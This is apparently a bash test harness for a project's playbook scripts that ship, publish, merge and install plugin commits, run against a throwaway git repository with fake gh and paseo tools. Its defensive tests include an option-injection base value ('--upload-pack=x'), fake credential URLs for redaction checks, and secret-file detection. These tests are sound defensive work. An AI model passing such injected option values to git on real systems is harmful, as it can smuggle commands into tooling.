#!/usr/bin/env bash
# Runs every playbooks/scripts/*.sh (except check.sh's npm run) against a throwaway repository,
# with fake gh and paseo commands. Prints "ok" / "FAIL" lines and "passed N failed M".
# Usage: harness.sh <repository root> <seed directory>
# The seed directory holds a copy of the repository's files (the wrapper tests/playbook-scripts.test.mjs
# builds it with node). If HARNESS_RESULTS names a file, each successful script result is appended
# there as "script-file-name<TAB>last stdout line".
# The playbook plugin's own variables (and gh's) in the caller's environment would change what the
# scripts do (PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES turns the refusals off): start from a clean one.
while IFS= read -r v; do unset "$v"; done < <(compgen -e | grep -E '^(PLAYBOOK_|GH_|GITHUB_)')
ROOT=$(cd "$1" && pwd)
SEEDSRC=$(cd "${2:?usage: harness.sh <repository root> <seed directory>}" && pwd)
HERE=$ROOT/tests/playbook-scripts
SC=$ROOT/playbooks/scripts
T=$(mktemp -d)
trap 'rm -rf "$T"' EXIT
export FAKE=$T/fake PATH=$HERE/bin:$PATH
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_SYSTEM=/dev/null GIT_TERMINAL_PROMPT=0
mkdir -p "$FAKE"
pass=0; fail=0; last=""

# expect <name> <want-exit> <pattern> <script> [VAR=value...]: runs the script in the clone.
expect() {
  local name=$1 want=$2 pat=$3 script=$4 out code; shift 4
  out=$(env "$@" "$SC/$script" 2>"$FAKE/err"); code=$?
  lastout=$out
  last=$(tail -n 1 <<<"$out")
  [ "$code" != 0 ] || [ -z "${HARNESS_RESULTS:-}" ] || printf '%s\t%s\n' "$script" "$last" >>"$HARNESS_RESULTS"
  # The plugin keeps only the last 4000 characters of output: the final line must stay well under that.
  if [ "$code" = "$want" ] && [ "${#last}" -lt 3500 ] && grep -q -- "$pat" <<<"$out $(cat "$FAKE/err")"; then pass=$((pass + 1)); echo "ok   $name"
  else fail=$((fail + 1)); echo "FAIL $name (exit $code, want $want, pattern $pat)"; tail -n 5 <<<"$out"; tail -n 5 "$FAKE/err"; fi
}
# survives <key>...: the last 4000 characters of the last expect's stdout still end in a JSON line
# whose outputs are exactly these keys, each a non-empty string.
survives() {
  local keys; keys=$(printf '%s\n' "$@" | jq -R . | jq -sc .)
  tail -c 4000 <<<"$lastout" | tail -n 1 | jq -e --argjson keys "$keys" \
    '(.outputs | keys) == ($keys | sort) and ([.outputs[] | select((type == "string" and length > 0) | not)] | length) == 0' >/dev/null
}
check() { if eval "$2"; then pass=$((pass + 1)); echo "ok   $1"; else fail=$((fail + 1)); echo "FAIL $1"; fi; }

# A copy of the working tree (tracked and untracked, not ignored; built by the wrapper) as the origin's main.
git init -q --bare -b main "$T/origin.git"
cp -R "$SEEDSRC" "$T/seed"
# The real changelog's Unreleased section changes with every PR: start from an empty one.
awk '/^## \[Unreleased\]/ {print; print ""; skip = 1; next} /^## \[/ {skip = 0} !skip' "$T/seed/CHANGELOG.md" >"$T/seed/CHANGELOG.new" && mv "$T/seed/CHANGELOG.new" "$T/seed/CHANGELOG.md"
git -C "$T/seed" init -q -b main && git -C "$T/seed" add -A && git -C "$T/seed" commit -qm seed
git -C "$T/seed" push -q "$T/origin.git" main
git clone -q "$T/origin.git" "$T/repo"
cd "$T/repo" || exit 1
echo '[]' >"$FAKE/prs.json"
B=PLAYBOOK_INPUT_BASE=main

echo "## lib"
out=$(bash -c '. "$1"; echo "see https://user:s3cret@github.com/o/r.git now" | redact' _ "$SC/lib.sh")
check "redact hides the credential" '! grep -q s3cret <<<"$out" && grep -q "https://\*\*\*@github.com" <<<"$out"'
out=$(bash -c '. "$1"; die "bad https://u:p4ss@h/x"' _ "$SC/lib.sh" 2>&1 || true)
check "die redacts stdout and stderr" '! grep -q p4ss <<<"$out"'
out=$(bash -c '. "$1"; clip 5 abc' _ "$SC/lib.sh")
check "clip leaves short text alone" '[ "$out" = abc ]'
out=$(bash -c '. "$1"; clip 5 abcdefgh' _ "$SC/lib.sh")
check "clip cuts long text and counts the rest" '[ "$out" = "abcde
... (3 more characters omitted)" ]'

out=$(bash -c '. "$1"; emit "" "ok" "{\"u\":\"see https://user:t0k3n@github.com/o/r.git\",\"n\":1}"' _ "$SC/lib.sh")
check "emit redacts a credential inside the outputs" '! grep -q t0k3n <<<"$out" && jq -e ".outputs.u == \"see https://***@github.com/o/r.git\" and .outputs.n == 1" <<<"$out" >/dev/null'
out=$(bash -c '. "$1"; emit "" "ok" "{\"a\":\"https://example.com\",\"b\":\"someone@example.com\"}"' _ "$SC/lib.sh")
check "emit leaves outputs that only look alike intact and valid" 'jq -e ".outputs == {a: \"https://example.com\", b: \"someone@example.com\"}" <<<"$out" >/dev/null'
# Whatever a command writes to stderr after lib.sh is sourced is redacted; stdout stays the result JSON.
out=$(bash -c '. "$1"; fake() { echo "fatal: unable to access https://u:s3cr3t@h/r.git/" >&2; }; fake; emit "" ok' _ "$SC/lib.sh" 2>"$T/lib.err")
check "stderr of a command run after sourcing lib.sh is redacted" '! grep -q s3cr3t "$T/lib.err" && grep -q "unable to access https://\*\*\*@h/r.git" "$T/lib.err"'
check "that leaves the result JSON on stdout intact" '[ "$(wc -l <<<"$out")" = 1 ] && jq -e ".summary == \"ok\" and .outputs == {}" <<<"$out" >/dev/null'

echo "## ship"
expect "preflight refuses main" 1 "ship from a feature branch" ship-preflight.sh $B
git switch -q -c feat/s
echo s=1 >.env && git add -f .env && git commit -qm env && git rm -q --cached .env && rm .env && git commit -qm "remove env" && echo hi >note.txt
expect "snapshot refuses a secret deleted in a later commit" 1 "look like secrets" snapshot.sh $B
git reset -q --hard origin/main && git clean -fdq

# What the push publishes: every commit, and files a commit touched that the final diff hides.
git switch -q -C feat/e origin/main
echo a >added.txt && echo k >keep.txt && git add -A && git commit -qm "add two files"
git rm -q added.txt && git commit -qm "remove one again"
expect "snapshot lists commits and files the final diff hides" 0 "keep.txt" snapshot.sh $B
check "snapshot reports the file added then removed" '[ "$(jq -r .outputs.extra_files <<<"$last")" = added.txt ]'
check "snapshot lists every commit with its subject" 'jq -r .outputs.commits <<<"$last" | grep -q "remove one again" && jq -r .outputs.commits <<<"$last" | grep -q "add two files"'
check "snapshot final files list leaves out the hidden one" '! jq -r .outputs.files <<<"$last" | grep -q added.txt'
git switch -q -C feat/m origin/main
echo m >m.txt && git add -A && git commit -qm "on branch"
git switch -q -c side origin/main && echo s >s.txt && git add -A && git commit -qm "on side" && git switch -q feat/m
git merge -q --no-ff -m "merge side" side
expect "snapshot refuses a merge commit" 1 "Rebase the branch onto origin/main" snapshot.sh $B
git switch -q -C feat/big origin/main
mkdir big && for n in $(seq 1 250); do echo x >"big/a-fairly-long-file-name-to-fill-the-list-$n.txt"; done
git add -A && git commit -qm "many files"
mkdir gone && for n in $(seq 1 150); do echo x >"gone/transient-file-with-a-long-name-for-the-hidden-list-$n.txt"; done
git add -A && git commit -qm "temporary files" && git rm -rq gone && git commit -qm "drop temporary files"
for n in $(seq 1 40); do git commit -q --allow-empty -m "commit $n with a subject long enough to take some room in the list of commits"; done
expect "snapshot with a huge change stays under the limit" 0 '"tree"' snapshot.sh $B
check "the huge snapshot survives the plugin keeping 4000 characters" 'survives tree files commits commit_count extra_files approved_branch approved_head'
check "the huge snapshot counts every commit" '[ "$(jq -r .outputs.commit_count <<<"$last")" = 43 ]'
check "the clipped commit list ends with how many commits are not shown" 'n=$(jq -r .outputs.commits <<<"$last" | wc -l); tail=$(jq -r .outputs.commits <<<"$last" | tail -n 1); [[ "$tail" =~ ^\.\.\.\ and\ ([0-9]+)\ more\ commit ]] && [ $((n - 1 + BASH_REMATCH[1])) = 43 ]'
check "the huge file list is clipped" '[ "$(jq -r ".outputs.files | length" <<<"$last")" -le 1500 ] && jq -r .outputs.files <<<"$last" | grep -q "more characters omitted"'
# Long commit subjects: each line is clipped, none is dropped silently while the rest fit.
git switch -q -C feat/long origin/main
for n in 1 2 3; do echo "$n" >"l$n.txt" && git add -A && git commit -qm "commit $n $(printf 'very-long-subject-%.0s' $(seq 1 30))"; done
expect "snapshot with long commit subjects" 0 '"commit_count":"3"' snapshot.sh $B
check "each long commit subject is clipped per line" 'jq -r .outputs.commits <<<"$last" | awk "length > 110 {bad = 1} END {exit bad}"'
check "the commit list names all three commits or says how many are missing" '[ "$(jq -r .outputs.commits <<<"$last" | grep -c "^[0-9a-f]\{7,\} commit")" = 3 ] || jq -r .outputs.commits <<<"$last" | grep -q "more commit"'
# Paths git would quote in line output (tab, newline, double quote): the secret check sees the real names.
git switch -q -C feat/q origin/main
mkdir $'dir\twith tab' && echo '{}' >$'dir\twith tab/credentials.json'
expect "snapshot refuses a path with a tab (a secret file in a tab directory)" 1 "contains a tab or a newline" snapshot.sh $B
rm -r $'dir\twith tab'
mkdir $'dir\nwith newline' && echo '{}' >$'dir\nwith newline/credentials.json'
expect "snapshot refuses a path with a newline" 1 "contains a tab or a newline" snapshot.sh $B
rm -r $'dir\nwith newline'
mkdir 'dq"d' && echo '{}' >'dq"d/credentials.json' && echo k >'a"b.pem'
expect "snapshot finds a secret in a directory with a double quote" 1 "dq\"d/credentials.json" snapshot.sh $B
expect "snapshot finds a secret file with a double quote in its name" 1 'a"b.pem' snapshot.sh $B
rm -r 'dq"d' 'a"b.pem'
mkdir $'dir\twith tab' && echo '{}' >$'dir\twith tab/credentials.json' && echo n >note-q.txt && git add -A && git commit -qm "tab dir" && git rm -rq $'dir\twith tab' && git commit -qm "remove tab dir"
expect "snapshot refuses a tab path that a later commit deleted" 1 "contains a tab or a newline" snapshot.sh $B
git switch -q feat/s 2>/dev/null; git branch -q -D feat/q; git clean -fdq
git switch -q feat/s && git branch -q -D feat/e feat/m feat/big feat/long side && git clean -fdq

# Guard on the playbooks' own files, and what it fetches.
git -C "$T/seed" push -q "$T/origin.git" main:side-branch
git switch -q -c feat/x
expect "the guard refuses an unusable base" 1 "unusable base" check.sh PLAYBOOK_INPUT_BASE="a b"
expect "the guard refuses a base that looks like an option" 1 "unusable base" check.sh PLAYBOOK_INPUT_BASE=--upload-pack=x
expect "preflight refuses a base that looks like an option, before any fetch" 1 "unusable base" ship-preflight.sh PLAYBOOK_INPUT_BASE=--upload-pack=x
expect "preflight refuses such a base also when script changes are allowed" 1 "unusable base" ship-preflight.sh PLAYBOOK_INPUT_BASE=--upload-pack=x PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES=yes
# A git whose diff or ref check fails although the fetch worked: the guard must refuse, not pass.
realgit=$(command -v git)
for failing in diff rev-parse; do
  mkdir -p "$T/fail-$failing"
  printf '#!/usr/bin/env bash\nif [ "$1" = %s ]; then echo "fatal: simulated failure" >&2; exit 128; fi\nexec %s "$@"\n' "$failing" "$realgit" >"$T/fail-$failing/git"
  chmod +x "$T/fail-$failing/git"
done
expect "the guard refuses when the comparison itself fails" 1 "could not compare" check.sh $B PATH="$T/fail-diff:$PATH"
expect "the guard refuses when the base ref cannot be verified" 1 "not a commit" check.sh $B PATH="$T/fail-rev-parse:$PATH"
echo "x" >>tests/playbook-scripts.test.mjs
expect "preflight refuses a changed test" 1 "tests/playbook-scripts.test.mjs" ship-preflight.sh $B
expect "a changed test is allowed when told to" 0 "commit" ship-preflight.sh $B PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES=yes
git checkout -q -- tests/playbook-scripts.test.mjs
echo "x" >>package.json
expect "preflight refuses a changed package.json" 1 "package.json" ship-preflight.sh $B
git checkout -q -- package.json
echo " " >>package-lock.json
expect "preflight refuses a changed package-lock.json" 1 "package-lock.json" ship-preflight.sh $B
git checkout -q -- package-lock.json
echo y >tests/untracked-new-file
expect "preflight refuses an untracked file under tests/" 1 "tests/untracked-new-file" ship-preflight.sh $B
rm tests/untracked-new-file
check "the guard tests left the tree clean" '[ -z "$(git status --porcelain)" ]'
expect "check passes when npm run check passes" 0 "npm run check passed" check.sh $B
touch "$FAKE/npm_fail"
expect "check fails with npm's output when npm run check fails" 1 "simulated failure of npm run check" check.sh $B
rm "$FAKE/npm_fail"
check "the guard fetched only the base branch" '! git rev-parse -q --verify refs/remotes/origin/side-branch >/dev/null'
expect "preflight refuses an empty change" 1 "nothing to ship" ship-preflight.sh $B
echo hi >note.txt; echo more >>README.md
expect "preflight ok" 0 "0 commit" ship-preflight.sh $B
echo "# edit" >>playbooks/scripts/lib.sh
expect "preflight refuses changed scripts" 1 "differ from origin/main" ship-preflight.sh $B
expect "check.sh refuses changed scripts before running npm" 1 "differ from origin/main" check.sh $B
expect "snapshot refuses changed scripts" 1 "differ from origin/main" snapshot.sh $B
expect "preflight allows changed scripts when told to" 0 "0 commit" ship-preflight.sh $B PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES=yes
git checkout -q -- playbooks/scripts/lib.sh
echo s=1 >.env; expect "snapshot refuses .env in the tree" 1 "look like secrets" snapshot.sh $B; rm .env
expect "snapshot ok" 0 "note.txt" snapshot.sh $B
tree=$(jq -r .outputs.tree <<<"$last"); abranch=$(jq -r .outputs.approved_branch <<<"$last"); ahead=$(jq -r .outputs.approved_head <<<"$last")
check "snapshot left the index alone" '[ -z "$(git diff --cached --name-only)" ]'
check "snapshot recorded branch and head" '[ "$abranch" = feat/x ] && [ "$ahead" = "$(git rev-parse HEAD)" ]'
P=($B PLAYBOOK_INPUT_TREE="$tree" PLAYBOOK_INPUT_APPROVED_BRANCH="$abranch" PLAYBOOK_INPUT_APPROVED_HEAD="$ahead" PLAYBOOK_INPUT_PR_TITLE="Add note" PLAYBOOK_INPUT_COMMIT_MESSAGE="Add note" "PLAYBOOK_INPUT_PR_BODY=line1
line2")
echo sneaky >extra.txt; expect "publish refuses a changed tree" 1 "changed since approval" publish.sh "${P[@]}"; rm extra.txt
git switch -q -c other; expect "publish refuses another branch" 1 "was approved" publish.sh "${P[@]}"; git switch -q feat/x; git branch -q -D other
git commit -q --allow-empty -m moved; expect "publish refuses a moved head" 1 "moved since approval" publish.sh "${P[@]}"; git reset -q --soft "$ahead"
check "nothing committed after refusals" '[ "$(git rev-list --count origin/main..HEAD)" = 0 ]'
expect "publish ok" 0 '"pr_number":7' publish.sh "${P[@]}"
sha=$(jq -r .outputs.head_sha <<<"$last")
check "pushed the approved commit" '[ "$(git ls-remote origin refs/heads/feat/x | cut -f1)" = "$sha" ]'
expect "publish rerun reuses the PR" 0 "reused" publish.sh "${P[@]}"
pushed=$(git rev-parse HEAD)
merge_commit=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -p "$ahead" -p "$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -m other)" -m "merge")
git reset -q --hard "$merge_commit"
expect "publish refuses a merge commit on the approved head" 1 "moved since approval" publish.sh "${P[@]}"
git reset -q --hard "$pushed"
cp "$FAKE/prs.json" "$FAKE/prs.one"
echo '[{"number":7,"url":"u","isCrossRepository":false},{"number":8,"url":"v","isCrossRepository":false}]' >"$FAKE/prs.json"
expect "publish refuses two PRs" 1 "found 2" publish.sh "${P[@]}"
cp "$FAKE/prs.one" "$FAKE/prs.json"

# The verified commit is what gets pushed (a git that advances the branch just before the push stands in
# for another process), and a retry accepts only a commit with the approved message.
mkdir -p "$T/pushrace"
printf '#!/usr/bin/env bash\nif [ "$1" = push ] && [ -f "%s/advance" ]; then rm "%s/advance"; b=$(git branch --show-current); git update-ref "refs/heads/$b" "$(git commit-tree "$(git rev-parse "HEAD^{tree}")" -p HEAD -m raced)"; fi\nexec %s "$@"\n' "$FAKE" "$FAKE" "$(command -v git)" >"$T/pushrace/git"
chmod +x "$T/pushrace/git"
git switch -q -C feat/y origin/main
echo y >y.txt
expect "snapshot of a second branch" 0 "y.txt" snapshot.sh $B
ytree=$(jq -r .outputs.tree <<<"$last"); yhead=$(jq -r .outputs.approved_head <<<"$last")
# Leading blank lines, a run of blank lines and trailing blanks: git commit -F stores it normalised.
ymsg=$'\n\nAdd y\n\n\nBody line  \n\n'
PY=($B PLAYBOOK_INPUT_TREE="$ytree" PLAYBOOK_INPUT_APPROVED_BRANCH=feat/y PLAYBOOK_INPUT_APPROVED_HEAD="$yhead" PLAYBOOK_INPUT_PR_TITLE="Add y" "PLAYBOOK_INPUT_COMMIT_MESSAGE=$ymsg" PLAYBOOK_INPUT_PR_BODY=b)
touch "$FAKE/advance"
expect "publish pushes the verified commit although the branch moved before the push" 0 '"pr_number":7' publish.sh "${PY[@]}" PATH="$T/pushrace:$PATH"
ysha=$(jq -r .outputs.head_sha <<<"$last")
check "the branch did move after the checks" '[ "$(git rev-parse HEAD)" != "$ysha" ] && [ "$(git rev-parse "$ysha^")" = "$yhead" ]'
check "the remote branch is the verified commit, not the moved tip" '[ "$(git ls-remote origin refs/heads/feat/y | cut -f1)" = "$ysha" ]'
git reset -q --hard "$ysha"
expect "publish rerun accepts the commit with the approved message although git normalised it" 0 "reused" publish.sh "${PY[@]}"
other=$(git commit-tree "$ytree" -p "$yhead" -m "other message")
git reset -q --soft "$other"
expect "publish refuses a single commit on the approved head with the approved tree and another message" 1 "moved since approval" publish.sh "${PY[@]}"
check "that refusal pushed nothing" '[ "$(git ls-remote origin refs/heads/feat/y | cut -f1)" = "$ysha" ]'
git switch -q feat/x && git branch -q -D feat/y && git push -q origin :refs/heads/feat/y
cp "$FAKE/prs.one" "$FAKE/prs.json"

C=(PLAYBOOK_INPUT_PR_NUMBER=7 PLAYBOOK_INPUT_HEAD_SHA="$sha" $B)
view() { jq -n --arg sha "${3:-$sha}" --argjson roll "$1" --arg m "${2:-MERGEABLE}" --arg base "${4:-main}" \
  '{state: "OPEN", baseRefName: $base, headRefOid: $sha, mergeable: $m, url: "U", statusCheckRollup: $roll, mergeCommit: null}' >"$FAKE/view.json"; }
ok='{"__typename":"CheckRun","name":"check","workflowName":"CI","status":"COMPLETED","conclusion":"SUCCESS"}'
cr() { jq -cn --arg n "$1" --arg w "$2" --arg s "$3" --arg c "$4" '{__typename: "CheckRun", name: $n, workflowName: $w, status: $s, conclusion: $c}'; }
view '[]'; expect "ci: no checks yet" 75 "waiting for required" wait-ci.sh "${C[@]}"
view "[$(cr check CI IN_PROGRESS "")]"; expect "ci: running" 75 "still running" wait-ci.sh "${C[@]}"
view "[$(cr codecov CI COMPLETED SUCCESS)]"; expect "ci: an unrelated success is not green" 75 "required check" wait-ci.sh "${C[@]}"
view "[$(cr check CI COMPLETED SKIPPED)]"; expect "ci: a skipped required check is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view "[$(cr check CI COMPLETED FAILURE)]"; expect "ci: failure is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
# A matrix can fail dozens of jobs: the final line must stay parsable (the plugin keeps the last 4000 characters).
many=$(cr check CI COMPLETED FAILURE); for i in $(seq 1 80); do many+=",$(cr "test (ubuntu-latest, node-20, shard-$i, with-a-long-matrix-name)" CI COMPLETED FAILURE)"; done
view "[$many]"; expect "ci: eighty failed jobs are red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
check "that line is short, parses and counts the names left out" '[ "${#last}" -lt 1000 ] && jq -e ".outcome == \"red\"" <<<"$last" >/dev/null && grep -q "more)" <<<"$last"'
check "that line still names the required check that failed" 'grep -q "check" <<<"$last"'
long=$(printf 'n%.0s' $(seq 1 5000))
view "[$ok,$(cr "$long" CI COMPLETED FAILURE)]"; expect "ci: one very long check name is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
check "that line is short and parses" '[ "${#last}" -lt 1000 ] && jq -e ".outcome == \"red\"" <<<"$last" >/dev/null'
view "[$ok]"; jq --arg u "https://example.invalid/$(printf 'u%.0s' $(seq 1 5000))" '.url = $u' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
expect "ci: a very long url does not lengthen a green line" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
check "that line is short too" '[ "${#last}" -lt 1000 ]'
view '[]'; jq --arg u "https://example.invalid/$(printf 'u%.0s' $(seq 1 5000))" '.url = $u' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
expect "ci: many required checks missing keep the waiting message short" 75 "waiting for required" wait-ci.sh "${C[@]}" PLAYBOOK_INPUT_REQUIRED_CHECKS="$(printf 'required-check-%s,' $(seq 1 100))"
check "that message is clipped" '[ "${#lastout}" -lt 1000 ]'
# gh failing with a credential URL on stderr: the plugin-visible stderr is redacted.
echo "fatal: unable to access 'https://oauth2:wc1t0k@github.com/o/r.git/'" >"$FAKE/gh_stderr"
expect "ci: a failing gh is retried" 75 "gh pr view failed" wait-ci.sh "${C[@]}"
check "ci: the credential gh printed is hidden on stderr" 'grep -q "unable to access" "$FAKE/err" && ! grep -q wc1t0k "$FAKE/err" && grep -q "https://\*\*\*@github.com" "$FAKE/err"'
rm "$FAKE/gh_stderr"
view '[{"__typename":"StatusContext","context":"check","state":"PENDING"}]'; expect "ci: pending status" 75 "still running" wait-ci.sh "${C[@]}"
view '[{"__typename":"StatusContext","context":"check","state":"ERROR"}]'; expect "ci: an errored commit status named check is not the CI job either" 75 "waiting for required check" wait-ci.sh "${C[@]}"
view "[$ok,{\"__typename\":\"StatusContext\",\"context\":\"deploy\",\"state\":\"ERROR\"}]"; expect "ci: an errored commit status of another context is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view '[{"__typename":"StatusContext","context":"check","state":"SUCCESS"}]'; expect "ci: a commit status named check is not the CI job" 75 "waiting for required check" wait-ci.sh "${C[@]}"
view "[$(cr check Other COMPLETED SUCCESS)]"; expect "ci: a check run of another workflow is not green" 75 "waiting for required check" wait-ci.sh "${C[@]}"
view "[$(cr check Other COMPLETED SUCCESS)]"; expect "ci: the required workflow can be changed" 0 '"outcome":"green"' wait-ci.sh "${C[@]}" PLAYBOOK_INPUT_REQUIRED_WORKFLOW=Other
view "[$ok]"; expect "ci: the required check of the required workflow is green" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
view "[$ok,$(cr lint CI COMPLETED SKIPPED)]"; expect "ci: green, an optional check may be skipped" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
view "[$ok]" CONFLICTING; expect "ci: conflict" 1 "conflicts" wait-ci.sh "${C[@]}"
view "[$ok]" MERGEABLE "$(git rev-parse origin/main)"; expect "ci: an older head is GitHub lag, wait" 75 "older head" wait-ci.sh "${C[@]}"
unrelated=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -m unrelated)
view "[$ok]" MERGEABLE "$unrelated"; expect "ci: a head that is not ours" 1 "not the approved" wait-ci.sh "${C[@]}"
view "[$ok]" MERGEABLE "$sha" dev; expect "ci: retargeted" 1 "now targets dev" wait-ci.sh "${C[@]}"
view "[$ok]" MERGEABLE "$sha" dev; expect "merge refuses a retargeted PR" 1 "targets dev" merge-pr.sh "${C[@]}"
view "[$ok]"; expect "merge refuses a moved head" 1 "moved past" merge-pr.sh PLAYBOOK_INPUT_PR_NUMBER=7 PLAYBOOK_INPUT_HEAD_SHA=deadbeef $B
view "[$ok]" MERGEABLE "$sha" dev; jq '.state = "MERGED"' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
expect "merge does not report an already merged PR of another base" 1 "not the approved main" merge-pr.sh "${C[@]}"
view "[$ok]"
# gh pr merge retargets the PR as it merges: the base is checked again afterwards.
touch "$FAKE/merge-retargets"
expect "merge notices a PR merged into another base and says the merge may have happened" 1 "may already have happened into dev" merge-pr.sh "${C[@]}"
rm -f "$FAKE/merge-retargets"
view "[$ok]"
expect "merge ok" 0 '"merge_commit":"abc"' merge-pr.sh "${C[@]}"
expect "merge rerun" 0 '"merge_commit":"abc"' merge-pr.sh "${C[@]}"
check "merge pinned to the head" 'grep -q -- "--match-head-commit $sha" "$FAKE/log"'

echo "## live-test"
git tag -a annot -m a origin/main && git push -q origin annot
reset_p() { jq -n --arg r "$T/origin.git" '[{id: "x-dev", remote: $r, commit: "old", status: "running", enabled: true}]' >"$FAKE/plugins.json"; }
I=PLAYBOOK_INPUT_PLUGIN_ID=x-dev
reset_p
expect "resolve a branch" 0 "$sha" resolve-ref.sh PLAYBOOK_INPUT_REF=feat/x
expect "resolve an annotated tag to its commit" 0 "$(git rev-parse origin/main)" resolve-ref.sh PLAYBOOK_INPUT_REF=annot
expect "resolve refuses an unknown ref" 1 "no branch or tag" resolve-ref.sh PLAYBOOK_INPUT_REF=nope
expect "resolve refuses a commit id origin does not have" 1 "does not have the commit" resolve-ref.sh PLAYBOOK_INPUT_REF=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
expect "install refuses a commit id origin does not have" 1 "does not have the commit" install-plugin.sh PLAYBOOK_INPUT_REF=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa $I
# A branch that moved on origin after this clone last fetched: the commit it names is not local yet.
git clone -q "$T/origin.git" "$T/racer"
git -C "$T/racer" -c user.name=t -c user.email=t@example.invalid commit -q --allow-empty -m "newer"
git -C "$T/racer" push -q origin HEAD:refs/heads/race-a HEAD:refs/heads/race-b
rsha=$(git -C "$T/racer" rev-parse HEAD)
check "the raced commit is not local yet" '! git cat-file -e "$rsha^{commit}" 2>/dev/null'
expect "resolve fetches a commit that its branch moved to" 0 "$rsha" resolve-ref.sh PLAYBOOK_INPUT_REF=race-a
check "the resolved commit exists locally" 'git cat-file -e "$rsha^{commit}"'
git update-ref -d refs/remotes/origin/race-b; git update-ref -d refs/remotes/origin/race-a; git gc -q --prune=now 2>/dev/null
expect "resolve gets a full commit id that is only on origin" 0 "$rsha" resolve-ref.sh PLAYBOOK_INPUT_REF="$rsha"
check "that commit exists locally too" 'git cat-file -e "$rsha^{commit}"'
# A commit made here and never pushed is not on origin: the installer could not fetch it.
lsha=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -p HEAD -m "local only")
expect "resolve refuses a local commit that was never pushed" 1 "not on origin, push it first" resolve-ref.sh PLAYBOOK_INPUT_REF="$lsha"
expect "install refuses a local commit that was never pushed" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$lsha" $I
git push -q origin "$lsha:refs/heads/pushed-once"
expect "resolve accepts that commit once it is on an origin branch" 0 "$lsha" resolve-ref.sh PLAYBOOK_INPUT_REF="$lsha"
# Deleted on the origin itself (another user), so this clone still holds a stale remote-tracking ref.
git -C "$T/origin.git" update-ref -d refs/heads/pushed-once
check "this clone still has the stale remote-tracking ref" 'git rev-parse -q --verify refs/remotes/origin/pushed-once >/dev/null'
expect "resolve refuses it again when the branch was deleted on origin" 1 "not on origin, push it first" resolve-ref.sh PLAYBOOK_INPUT_REF="$lsha"
check "the deleted branch's remote-tracking ref was pruned" '! git rev-parse -q --verify refs/remotes/origin/pushed-once >/dev/null'
echo "# edit" >>playbooks/scripts/lib.sh
expect "resolve refuses changed scripts" 1 "differ from origin/main" resolve-ref.sh PLAYBOOK_INPUT_REF=feat/x
expect "install refuses changed scripts" 1 "differ from origin/main" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
git checkout -q -- playbooks/scripts/lib.sh
# A restore refused because main's scripts changed meanwhile: the plugin stays put, and the message says how to restore by hand.
echo "# edit" >>tests/playbook-scripts.test.mjs
updates=$(grep -c "paseo plugin update" "$FAKE/log" || true)
expect "restore refused by the guard says the plugin is still on the test commit" 1 "x-dev is still on the test commit $sha" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
check "that refusal gives the manual restore command" 'grep -q "paseo plugin update x-dev --ref main" <<<"$lastout $(cat "$FAKE/err")"'
check "that refusal changed nothing in paseo" '[ "$(grep -c "paseo plugin update" "$FAKE/log" || true)" = "$updates" ]'
git checkout -q -- tests/playbook-scripts.test.mjs
expect "install refuses a non -dev id" 1 "ending in -dev" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" PLAYBOOK_INPUT_PLUGIN_ID=x
expect "install pins a commit" 0 '"previous_commit":"old"' install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
check "install gave paseo the commit" 'grep -q -- "--ref $sha" "$FAKE/log" && ! grep -q -- "--ref feat/x" "$FAKE/log"'
check "the plugin now runs that commit" '[ "$(jq -r ".[0].commit" "$FAKE/plugins.json")" = "$sha" ]'
expect "restore refuses when someone changed the plugin" 1 "someone changed it" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT=0000000000000000000000000000000000000000 $I
expect "restore ok when the plugin is as left" 0 "$(git rev-parse origin/main)" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
updates=$(grep -c "paseo plugin update" "$FAKE/log")
expect "restore rerun after a restart succeeds when the plugin already runs the target" 0 "unknown (already at target)" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
check "that rerun did not call paseo plugin update" '[ "$(grep -c "paseo plugin update" "$FAKE/log")" = "$updates" ]'
expect "install of the commit that already runs is idempotent too" 0 "already runs" install-plugin.sh PLAYBOOK_INPUT_REF=main $I
echo '[]' >"$FAKE/plugins.json"
check "restore gave paseo the commit, not the branch name" '! grep -q -- "--ref main" "$FAKE/log" && grep -q -- "--ref $(git rev-parse origin/main)" "$FAKE/log"'
echo "fatal: unable to access 'https://oauth2:p1ugt0k@host.example/r.git/'" >"$FAKE/paseo_noise"; touch "$FAKE/paseo_fail"
expect "install shows paseo's failure" 1 "paseo plugin install failed" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
